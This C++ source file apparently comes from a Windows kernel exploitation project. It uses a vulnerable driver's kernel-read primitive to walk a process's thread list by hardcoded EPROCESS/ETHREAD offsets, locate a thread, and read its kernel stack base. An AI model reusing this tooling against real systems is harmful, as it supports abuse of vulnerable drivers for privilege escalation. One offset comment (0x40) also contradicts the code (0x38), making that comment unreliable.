#include "thread.h"

UINT64 tidfinder(VulnerableDriver& driver, DWORD tid) {//finding ethread, then looking for the tid in this process.
    DWORD mypid = GetCurrentProcessId();
    UINT64 myprocess = getprocessbypid(driver, mypid);

    UINT64 head = myprocess + 0x370; //ThreadHeadList in eprocess

    UINT64 currentflink;
    driver.Read(&currentflink, head, 0x8);

    //printf("debugging cause i suck at programming. myprocess head: %llx.\n my head : %llx\n, my flink: %llx", myprocess, head, currentflink);
    while (currentflink != head && currentflink != 0) {


        UINT64 ethread = currentflink - 0x578; //get base of curent thread. 578 is thread list entry. 

        UINT64 currentid;

        driver.Read(&currentid, ethread + 0x508 + 0x8, 0x8); //cid of thread
        //printf("lower debugger. currentid: %llx\n", currentid);

        if (currentid == (UINT64)tid) {
            return ethread;
        }

        driver.Read(&currentflink, currentflink, 0x8); //flink of thread 
    }
    return 0;
}

UINT64 stackbasefinder(VulnerableDriver& driver, UINT64 ethread) {
    //the ethread strcuture at 0x0 points to kthread struct
    //ktrhead 0x40 offset is stack base. 
    UINT64 stackbase;
    driver.Read(&stackbase, ethread + 0x38, 0x8);
    return stackbase;
}